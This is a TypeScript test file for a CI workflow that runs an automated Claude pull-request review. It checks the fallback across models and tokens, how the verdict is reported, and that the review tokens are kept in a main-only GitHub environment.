const NOTHING = { type: 'result', subtype: 'success', is_error: true, total_cost_usd: 0, modelUsage: {} }
const records = (...messages: object[]) => JSON.stringify(messages, null, 2)

type Rev11 = { record: string; next: string; ifNoBackup?: string; backup: boolean; verdict?: string }
/** Runs the check on each case; what comes back is each case with the token it named (`next=`) and whether the record is gone. */
function rev11(cases: [string, Rev11, string][]): { got: string[]; want: string[] } {
  const got: string[] = [], want: string[] = []
  for (const [what, c, next] of cases) {
    withTemp(temp => {
      const record = join(temp, 'claude-execution-output.json')
      writeFileSync(record, c.record)
      if (c.verdict) writeFileSync(join(temp, 'claude-review-verdict'), c.verdict)
      const env: Record<string, string> = { NEXT: c.next, HAS_BACKUP: String(c.backup) }
      if (c.ifNoBackup) env.IF_NO_BACKUP = c.ifNoBackup
      const r = runScript(CHECKS[0]!.name, env, temp)
      assert.equal(r.status, 0, `${what}: ${r.out}`)
      got.push(`${what}: ${r.outputs.trim()}${existsSync(record) ? '' : ', record removed'}`)
      want.push(`${what}: next=${next}${next === '' ? '' : ', record removed'}`)
    })
  }
  return { got, want }
}

test("REV-11 a failed run whose own model wrote nothing starts the next run, though Haiku answered before the first turn", () => {
  const { got, want } = rev11([
    ['Fable on the main token, only Haiku answered: Fable on the backup token next', { record: records(INIT_FABLE, ONLY_HAIKU), next: 'backup', ifNoBackup: 'main', backup: true }, 'backup'],
    ['Fable on the main token, only Haiku answered, no backup secret: Opus on the main token next', { record: records(INIT_FABLE, ONLY_HAIKU), next: 'backup', ifNoBackup: 'main', backup: false }, 'main'],
    ['Fable on the main token is in the usage but wrote nothing', { record: records(INIT_FABLE, FABLE_SILENT), next: 'backup', ifNoBackup: 'main', backup: true }, 'backup'],
    ['Fable on the backup token, only Haiku answered: Opus on the main token next', { record: records(INIT_FABLE, ONLY_HAIKU), next: 'main', backup: true }, 'main'],
    ['Opus on the main token is judged by what Opus wrote: Opus on the backup token next', { record: records(INIT_OPUS, ONLY_HAIKU), next: 'backup', backup: true }, 'backup'],
    ['Opus wrote nothing although Fable is in the usage: the run is judged by its own model', { record: records(INIT_OPUS, wrote('claude-fable-5-2')), next: 'backup', backup: true }, 'backup'],
    ['the old shape with its init message (no cost, no model in the usage) still reached no model', { record: records(INIT_FABLE, NOTHING), next: 'backup', ifNoBackup: 'main', backup: true }, 'backup'],
  ])
  assert.deepEqual(got, want)
})

test("REV-11 a run whose own model wrote something is never followed by another; a verdict still stops the chain first", () => {
  const { got, want } = rev11([
    ['Fable on the main token wrote', { record: records(INIT_FABLE, wrote('claude-fable-5-2')), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['Fable on the main token wrote, no backup secret: no Opus run on the main token either', { record: records(INIT_FABLE, wrote('claude-fable-5-2')), next: 'backup', ifNoBackup: 'main', backup: false }, ''],
    ['Fable on the backup token wrote', { record: records(INIT_FABLE, wrote('claude-fable-5-2')), next: 'main', backup: true }, ''],
    ['Opus on the main token wrote', { record: records(INIT_OPUS, wrote('claude-opus-5-6')), next: 'backup', backup: true }, ''],
    ['a verdict was recorded although only Haiku answered', { record: records(INIT_FABLE, ONLY_HAIKU), verdict: 'block\na finding', next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the run ended without an error', { record: records(INIT_FABLE, { ...FABLE_SILENT, is_error: false }), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
  ])
  assert.deepEqual(got, want)
})

test('REV-11 a record that names no model of its own is judged as before; one the check cannot read starts nothing', () => {
  const cases: [string, Rev11, string][] = [
    ['no init message, a cost: judged as before', { record: records(ONLY_HAIKU), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['no init message, no cost and no model in the usage: judged as before', { record: records(NOTHING), next: 'backup', ifNoBackup: 'main', backup: true }, 'backup'],
    ['an init message without a model, a cost', { record: records(init(), ONLY_HAIKU), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['an init message whose model is empty, a cost', { record: records(init(''), ONLY_HAIKU), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['an init message whose model is not a name, a cost', { record: records(init(5), ONLY_HAIKU), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the result lists no usage at all but a cost', { record: records(INIT_FABLE, { type: 'result', is_error: true, total_cost_usd: 1.19 }), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the result lists no usage at all and no cost: judged as before', { record: records(INIT_FABLE, { type: 'result', is_error: true, total_cost_usd: 0 }), next: 'backup', ifNoBackup: 'main', backup: true }, 'backup'],
    // The shape the action prints to its log (sanitizeModelUsage): the model is listed without its token counts.
    ['the run\'s model is listed without its token counts', { record: records(INIT_FABLE, { ...ONLY_HAIKU, modelUsage: { 'claude-haiku-5-5': { contextWindow: 1000000, maxOutputTokens: 128000 }, 'claude-fable-5-2': { contextWindow: 1000000, maxOutputTokens: 128000 } } }), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the run\'s model wrote a count that is not a number', { record: records(INIT_FABLE, { ...ONLY_HAIKU, modelUsage: { 'claude-fable-5-2': { outputTokens: '0' } } }), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the usage is not a list of models', { record: records(INIT_FABLE, { ...ONLY_HAIKU, modelUsage: ['claude-haiku-5-5'] }), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['no result message', { record: records(INIT_FABLE), next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the record is not JSON', { record: '[{"type": "system", "subtype": "init", "model": "claude-fable-5-2"}, {"type": "result", "is_err', next: 'backup', ifNoBackup: 'main', backup: true }, ''],
    ['the record is empty', { record: '', next: 'backup', ifNoBackup: 'main', backup: true }, ''],
  ]
  const { got, want } = rev11(cases)
  assert.deepEqual(got, want)
})

// The four runs and the three checks as GitHub would run them: each step's `if:` read from the workflow and decided on
// the outcomes and outputs of the steps before it, each check run with bash with its own `env:` from the workflow, then
// "Enforce verdict" with its own. A run either reaches no model (fails with REV-3's record of no model), records a
// verdict or reaches its model and stops without one (a limit in the middle, a timeout). `record` writes the record of
// a run from its model and what it does (REV-11 gives the record of a run whose Haiku answered and its model did not).
type Does = 'no model' | 'verdict' | 'stopped'
const oldRecord = (_model: string, what: Does) => (what === 'no model' ? NO_MODEL : SOME_MODEL)
function chain(backup: boolean, does: Record<string, Does>, record = oldRecord): { started: string[]; by: string; status: number | null } {
  const lines = WORKFLOW.split('\n')
  const first = lines.indexOf(`      - name: ${REVIEWS[0]!.name}`)
  const last = lines.indexOf(`      - name: ${REVIEWS[REVIEWS.length - 1]!.name}`)
  assert.ok(first > 0 && last > first, 'the first and the last run are in the workflow')
  const names = lines.slice(first, last + 1).flatMap(l => /^ {6}- name: (.*)$/.exec(l)?.[1] ?? [])
  const outcome: Record<string, string> = {}
  const outputs: Record<string, Record<string, string>> = {}
  const holds = (expr: string) => expr.split(' || ').some(part => {
    let m = /^steps\.(\w+)\.outcome == '(\w*)'$/.exec(part)
    if (m) return (outcome[m[1]!] ?? '') === m[2]
    m = /^steps\.(\w+)\.outputs\.(\w+) == '(\w*)'$/.exec(part)
    if (m) return (outputs[m[1]!]?.[m[2]!] ?? '') === m[3]
    assert.fail(`the condition "${part}" is not one this test can decide`)
  })
  return withTemp(temp => {
    const started: string[] = []
    for (const name of names) {
      const block = stepBlock(name)
      const id = /^ {8}id: (\w+)$/m.exec(block)?.[1]
      assert.ok(id, `${name} has an id`)
      const when = /^ {8}if: \$\{\{ (.*) \}\}$/m.exec(block)?.[1]
      const out: Record<string, string> = {}
      outputs[id] = out
      if (when !== undefined && !holds(when)) {
        outcome[id] = 'skipped'
        continue
      }
      if (/^ {8}uses: anthropics\/claude-code-action@/m.test(block)) {
        started.push(id)
        // A run the case does not name records a verdict: a run that should not start shows in `started`.
        const what = does[id] ?? 'verdict'
        writeFileSync(join(temp, 'claude-execution-output.json'), record(review(id).model, what))
        if (what === 'verdict') writeFileSync(join(temp, 'claude-review-verdict'), `pass\nread by ${id}\n`)
        outcome[id] = what === 'verdict' ? 'success' : 'failure'
        continue
      }
      assert.match(block, /^ {8}run: (&reached_model \||\*reached_model)$/m, `${name} is a run of the action or the check between two runs`)
      const env: Record<string, string> = {}
      for (const [k, v] of Object.entries(stepEnv(name))) {
        if (v === "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN_BACKUP != '' }}") env[k] = String(backup)
        else {
          assert.doesNotMatch(v, /\$\{\{/, `${name}: ${k} is an expression this test cannot fill in`)
          env[k] = v
        }
      }
      const r = runScript(CHECKS[0]!.name, env, temp)
      assert.equal(r.status, 0, `${name}: ${r.out}`)
      outcome[id] = 'success'
      for (const l of r.outputs.split('\n')) {
        const m = /^(\w+)=(.*)$/.exec(l)
        if (m) out[m[1]!] = m[2]!
      }
    }
    const env: Record<string, string> = {}
    for (const [k, v] of Object.entries(stepEnv('Enforce verdict'))) {
      const m = /^\$\{\{ steps\.(\w+)\.outcome \}\}$/.exec(v)
      assert.ok(m, `Enforce verdict: ${k} is the outcome of a step`)
      env[k] = outcome[m[1]!] ?? ''
    }
    const v = runScript('Enforce verdict', env, temp)
    return { started, by: /^by=(.*)$/m.exec(v.outputs)?.[1] ?? '', status: v.status }
  })
}

test('REV-10 a run starts only when the one before it reached no model: Fable on both tokens, then Opus on both', () => {
  const MF = 'Fable 5.2 high on the main token', BF = 'Fable 5.2 high on the backup token'
  const MO = 'Opus 5.6 xhigh on the main token', BO = 'Opus 5.6 xhigh on the backup token'
  const cases: [string, boolean, Record<string, Does>, string[], string, number][] = [
    ['Fable answers on the main token', true, { review: 'verdict' }, ['review'], MF, 0],
    ['Fable reaches no model on the main token and answers on the backup token', true, { review: 'no model', review_backup: 'verdict' }, ['review', 'review_backup'], BF, 0],
    ['Fable reaches no model on both tokens, Opus answers on the main token', true, { review: 'no model', review_backup: 'no model', review_opus: 'verdict' }, ['review', 'review_backup', 'review_opus'], MO, 0],
    ['only Opus on the backup token reaches its model', true, { review: 'no model', review_backup: 'no model', review_opus: 'no model', review_backup_opus: 'verdict' }, ['review', 'review_backup', 'review_opus', 'review_backup_opus'], BO, 0],
    ['no run reaches a model', true, { review: 'no model', review_backup: 'no model', review_opus: 'no model', review_backup_opus: 'no model' }, ['review', 'review_backup', 'review_opus', 'review_backup_opus'], BO, 1],
    // The edge: without a backup token, Fable on the main token is still followed by Opus on the main token.
    ['no backup token: Fable reaches no model, Opus answers on the main token', false, { review: 'no model', review_opus: 'verdict' }, ['review', 'review_opus'], MO, 0],
    ['no backup token: neither Fable nor Opus reaches a model', false, { review: 'no model', review_opus: 'no model' }, ['review', 'review_opus'], MO, 1],
    // A run that reached its model is followed by nothing, verdict or not: no comment is posted or billed twice.
    ['Fable reaches its model on the main token and stops without a verdict', true, { review: 'stopped' }, ['review'], MF, 1],
    ['no backup token: Fable reaches its model and stops without a verdict', false, { review: 'stopped' }, ['review'], MF, 1],
    ['Fable reaches its model on the backup token and stops without a verdict', true, { review: 'no model', review_backup: 'stopped' }, ['review', 'review_backup'], BF, 1],
    ['Opus reaches its model on the main token and stops without a verdict', true, { review: 'no model', review_backup: 'no model', review_opus: 'stopped' }, ['review', 'review_backup', 'review_opus'], MO, 1],
  ]
  for (const [what, backup, does, started, by, status] of cases) {
    const got = chain(backup, does)
    assert.deepEqual(got.started, started, `${what}: the runs that started`)
    assert.equal(got.by, by, `${what}: the run the result names`)
    assert.equal(got.status, status, `${what}: ${status === 0 ? 'the verdict passes' : 'no verdict, the review is red'}`)
  }
})

test('REV-11 the chain goes on when only Haiku answered before the first turn and stops once a run\'s own model wrote', () => {
  // Each run's record as Claude Code writes it: the init message names the run's model, Haiku's side task always
  // answered; the run's own model wrote nothing or something.
  const haiku = (model: string, what: Does) => records(init(model), what === 'no model' ? ONLY_HAIKU : wrote(model))
  const MF = 'Fable 5.2 high on the main token', BF = 'Fable 5.2 high on the backup token'
  const MO = 'Opus 5.6 xhigh on the main token', BO = 'Opus 5.6 xhigh on the backup token'
  const cases: [string, boolean, Record<string, Does>, string[], string, number][] = [
    ['Fable gets no answer on the main token and answers on the backup token', true, { review: 'no model', review_backup: 'verdict' }, ['review', 'review_backup'], BF, 0],
    ['Fable gets no answer on both tokens, Opus answers on the main token', true, { review: 'no model', review_backup: 'no model', review_opus: 'verdict' }, ['review', 'review_backup', 'review_opus'], MO, 0],
    ['no run gets an answer from its model', true, { review: 'no model', review_backup: 'no model', review_opus: 'no model', review_backup_opus: 'no model' }, ['review', 'review_backup', 'review_opus', 'review_backup_opus'], BO, 1],
    ['no backup token: Fable gets no answer, Opus answers on the main token', false, { review: 'no model', review_opus: 'verdict' }, ['review', 'review_opus'], MO, 0],
    ['Fable writes on the main token and stops without a verdict', true, { review: 'stopped' }, ['review'], MF, 1],
    ['Fable writes on the backup token and stops without a verdict', true, { review: 'no model', review_backup: 'stopped' }, ['review', 'review_backup'], BF, 1],
    ['Opus writes on the main token and stops without a verdict', true, { review: 'no model', review_backup: 'no model', review_opus: 'stopped' }, ['review', 'review_backup', 'review_opus'], MO, 1],
  ]
  const got = cases.map(([what, backup, does]) => [what, chain(backup, does, haiku)])
  assert.deepEqual(got, cases.map(([what, , , started, by, status]) => [what, { started, by, status }]))
})

test('REV-3 the result says which model and token gave the verdict, in the job summary and in the commit status', () => {
  type Outcomes = { mainFable: string; backupFable: string; mainOpus: string; backupOpus: string }
  const runs = (o: Outcomes) => ({ RUN_MAIN_FABLE: o.mainFable, RUN_BACKUP_FABLE: o.backupFable, RUN_MAIN_OPUS: o.mainOpus, RUN_BACKUP_OPUS: o.backupOpus })
  const cases: [Outcomes, string][] = [
    [{ mainFable: 'success', backupFable: 'skipped', mainOpus: 'skipped', backupOpus: 'skipped' }, 'Fable 5.2 high on the main token'],
    [{ mainFable: 'failure', backupFable: 'success', mainOpus: 'skipped', backupOpus: 'skipped' }, 'Fable 5.2 high on the backup token'],
    [{ mainFable: 'failure', backupFable: 'failure', mainOpus: 'success', backupOpus: 'skipped' }, 'Opus 5.6 xhigh on the main token'],
    // No backup token: Opus on the main token follows Fable on the main token.
    [{ mainFable: 'failure', backupFable: 'skipped', mainOpus: 'success', backupOpus: 'skipped' }, 'Opus 5.6 xhigh on the main token'],
    [{ mainFable: 'failure', backupFable: 'failure', mainOpus: 'failure', backupOpus: 'success' }, 'Opus 5.6 xhigh on the backup token'],
  ]
  for (const [outcomes, by] of cases) {
    withTemp(temp => {
      writeFileSync(join(temp, 'claude-review-verdict'), 'pass\nevery file read')
      const r = runScript('Enforce verdict', runs(outcomes), temp)
      assert.equal(r.status, 0, r.out)
      assert.match(r.outputs, new RegExp(`^by=${by}$`, 'm'), JSON.stringify(outcomes))
      assert.ok(r.summary.includes(`Reviewed by ${by}`), r.summary)
    })
  }
  // No verdict: the step fails and still says which run came last (Opus on the main token reached its model).
  withTemp(temp => {
    const none = runScript('Enforce verdict', runs({ mainFable: 'failure', backupFable: 'failure', mainOpus: 'failure', backupOpus: 'skipped' }), temp)
    assert.notEqual(none.status, 0)
    assert.match(none.outputs, /^by=Opus 5\.6 xhigh on the main token$/m)
    assert.match(none.out, /the last run: Opus 5\.6 xhigh on the main token/)
  })
  // The job hands it to the report, which writes it into the status.
  assert.match(WORKFLOW, /^ {6}by: \$\{\{ steps\.verdict\.outputs\.by \}\}$/m, 'the job output')
  assert.match(stepBlock('Enforce verdict'), /^ {8}id: verdict$/m)
  const post = stepBlock('Post foxleague-agent/review')
  assert.match(post, /^ {10}BY: \$\{\{ needs\.claude-review\.outputs\.by \}\}$/m)
  withTemp(temp => {
    const bin = join(temp, 'bin')
    mkdirSync(bin)
    writeFileSync(join(bin, 'gh'), `#!/usr/bin/env bash\nprintf '%s\\n' "$@" > "${bin}/args"\n`)
    chmodSync(join(bin, 'gh'), 0o755)
    for (const [result, text] of [['success', 'Claude review: PASS by Fable 5.2 high on the backup token'], ['failure', 'Claude review: no PASS (failure) by Fable 5.2 high on the backup token']]) {
      const r = runScript('Post foxleague-agent/review', { PATH: `${bin}:${process.env.PATH ?? ''}`, RESULT: result!, BY: 'Fable 5.2 high on the backup token', SHA: 'abc', RUN: 'https://example.invalid/run', GH_TOKEN: 'x', GITHUB_REPOSITORY: 'foxsyai/foxleague-agent' }, temp)
      assert.equal(r.status, 0, r.out)
      assert.ok(readFileSync(join(bin, 'args'), 'utf8').split('\n').includes(`description=${text}`), readFileSync(join(bin, 'args'), 'utf8'))
    }
  })
})

// REV-12 (owner, 2026-12-22; as foxsyai/mvxsafe c386e30 and foxsyai/mvxvest #53, read only): the review tokens were
// repository secrets, which GitHub hands to a workflow run on any branch, so anyone with write access could push a
// branch whose own workflow reads them. Secrets of an environment whose deployment branches are main only reach only a
// job that runs for main, as the App's key in the environment "checks" does (P5-2). The review runs on
// pull_request_target, whose ref is main, so its job runs in the environment "review". An environment's secret wins
// over a repository secret of the same name: the job keeps working whichever the owner sets or deletes first.
const WORKFLOW_DIR = join(REPO, '.github/workflows')
const WORKFLOW_FILES = readdirSync(WORKFLOW_DIR).filter(f => /\.ya?ml$/.test(f)).sort()
const CREDENTIAL_STEP = 'Require a credential (CLAUDE_CODE_OAUTH_TOKEN or ANTHROPIC_API_KEY)'

/** Each line of a workflow with the job it belongs to: null above `jobs:` (the file's comment and settings). */
function jobLines(text: string): { job: string | null; text: string }[] {
  let job: string | null = null, inJobs = false
  return text.split('\n').map(l => {
    if (/^jobs:\s*$/.test(l)) inJobs = true
    else if (/^[^\s#]/.test(l)) { inJobs = false; job = null }
    else if (inJobs) job = /^ {2}([\w-]+):\s*$/.exec(l)?.[1] ?? job
    return { job, text: l }
  })
}

/** The lines of a job above its steps: where it runs and with what. */
function jobHead(job: string, text = WORKFLOW): string {
  const lines = text.split('\n')
  const at = lines.indexOf(`  ${job}:`)
  const steps = lines.findIndex((l, i) => i > at && l === '    steps:')
  assert.ok(at > 0 && steps > at, `the workflow has a job ${job} with steps`)
  return lines.slice(at + 1, steps).join('\n')
}

/** The environment of every job of every workflow that names one, as `<file> <job>`. */
function environments(files: Record<string, string>): Record<string, string> {
  const found: Record<string, string> = {}
  for (const [file, text] of Object.entries(files)) {
    const lines = jobLines(text)
    for (const [i, l] of lines.entries()) {
      const m = /^ {4}environment:(.*)$/.exec(l.text)
      if (!m) continue
      const name = m[1]!.trim() || (/^ {6}name: (.*)$/.exec(lines[i + 1]?.text ?? '')?.[1] ?? '(no name)')
      found[`${file} ${l.job}`] = name.trim().replace(/^(['"])(.*)\1$/, '$2')
    }
  }
  return found
}

/** Where a workflow names the review's credentials: in a job, in a comment above the jobs or in a setting there. */
function credentialPlaces(file: string, text: string): string[] {
  const at = jobLines(text).filter(l => /CLAUDE_CODE_OAUTH_TOKEN|ANTHROPIC_API_KEY/.test(l.text)).map(l =>
    l.job !== null ? `${file} job ${l.job}` : `${file} ${/^\s*#/.test(l.text) ? 'comment' : 'setting'} above the jobs`)
  return [...new Set(at)]
}

const ALL_WORKFLOWS = Object.fromEntries(WORKFLOW_FILES.map(f => [f, readFileSync(join(WORKFLOW_DIR, f), 'utf8')]))

test('REV-12 the review job runs in the environment review, which only main may use; no other job does', () => {
  assert.deepEqual(environments(ALL_WORKFLOWS), {
    'claude-review.yml claude-review': 'review',
    'claude-review.yml report': 'checks',
    'report-ci.yml report': 'checks',
  }, 'the environment of each job that names one')
  assert.match(jobHead('claude-review'), /^ {4}environment: review$/m, 'the job itself, so every run of the review reads the tokens from there')
})

test("REV-12 the report jobs keep the App's key in the environment checks", () => {
  assert.match(jobHead('report'), /^ {4}environment: checks$/m, 'claude-review.yml')
  assert.match(jobHead('report', ALL_WORKFLOWS['report-ci.yml'] ?? ''), /^ {4}environment: checks$/m, 'report-ci.yml')
  const env = environments(ALL_WORKFLOWS)
  for (const [file, text] of Object.entries(ALL_WORKFLOWS)) {
    for (const l of jobLines(text).filter(x => /secrets\.CHECKS_APP_PRIVATE_KEY/.test(x.text))) {
      assert.equal(env[`${file} ${l.job}`], 'checks', `${file}: the job ${l.job} reads the App's key in the environment checks`)
    }
  }
})

test('REV-12 no job but the review names its credentials in any workflow; none takes every secret at once', () => {
  // The check sees a credential named in another job or in a setting of the workflow.
  const other = 'env:\n  X: ${{ secrets.ANTHROPIC_API_KEY }}\njobs:\n  a:\n    steps:\n      - run: echo\n  b:\n    # the CLAUDE_CODE_OAUTH_TOKEN\n    steps: []\n'
  assert.deepEqual(credentialPlaces('x.yml', other), ['x.yml setting above the jobs', 'x.yml job b'])
  const found = Object.entries(ALL_WORKFLOWS).flatMap(([file, text]) => credentialPlaces(file, text))
  assert.deepEqual(found.sort(), ['claude-review.yml comment above the jobs', 'claude-review.yml job claude-review'],
    'only the setup comment and the review job name CLAUDE_CODE_OAUTH_TOKEN, its backup or ANTHROPIC_API_KEY')
  for (const [file, text] of Object.entries(ALL_WORKFLOWS)) {
    assert.doesNotMatch(text, /toJSON\(\s*secrets\s*\)|secrets:\s*inherit/i, `${file} hands no job every secret without naming them`)
  }
})

test('REV-12 a missing credential says the token is set in the environment review, with the command that sets it there', () => {
  // GitHub fills in the expression before the shell sees the script.
  const script = stepScript(CREDENTIAL_STEP, WORKFLOW.replaceAll('${{ github.repository }}', 'foxsyai/foxleague-agent'))
  withTemp(temp => {
    const file = join(temp, 'credential.sh')
    writeFileSync(file, script)
    const run = (env: Record<string, string>) => {
      const r = spawnSync('bash', ['--noprofile', '--norc', '-e', file], { cwd: temp, encoding: 'utf8', timeout: 60_000, env: { ...CLEAN_ENV, ...env } })
      return { status: r.status, said: r.stdout + r.stderr }
    }
    const none = run({ KEY: '', OAUTH: '' })
    assert.equal(none.status, 1, none.said)
    assert.match(none.said, /is set in the environment review, so the agent review cannot run/, none.said)
    assert.ok(none.said.includes('gh secret set CLAUDE_CODE_OAUTH_TOKEN --env review --repo foxsyai/foxleague-agent'), none.said)
    assert.doesNotMatch(none.said, /repository secret|gh secret set \S+ --repo/, 'no word of a repository secret')
    // Either credential lets the review go on, as before.
    assert.equal(run({ KEY: '', OAUTH: 'set' }).status, 0)
    assert.equal(run({ KEY: 'set', OAUTH: '' }).status, 0)
  })
})

test('REV-12 the setup sets both tokens in the environment review, then deletes the repository secrets of their names', () => {
  const head = WORKFLOW.slice(0, WORKFLOW.indexOf('\nname: claude-review\n'))
  const folded = head.split('\n').map(l => l.replace(/^#/, '').trim()).join(' ')
  const setup = folded.slice(folded.indexOf('Setup (once'))
  assert.ok(setup.startsWith('Setup (once'), 'the comment at the top of the workflow holds the setup')
  for (const token of ['CLAUDE_CODE_OAUTH_TOKEN', 'CLAUDE_CODE_OAUTH_TOKEN_BACKUP']) {
    assert.ok(setup.includes(`gh secret set ${token} --env review --repo foxsyai/foxleague-agent`), `${token} is set in the environment review: ${setup}`)
  }
  assert.doesNotMatch(setup, /gh secret set \S+ --repo/, 'no token is set as a repository secret')
  assert.match(setup, /the environment "review", which only main may use/)
  assert.match(setup, /delete the repository secrets of these names/)
  assert.match(setup, /the job reads both, the environment's first/)
})
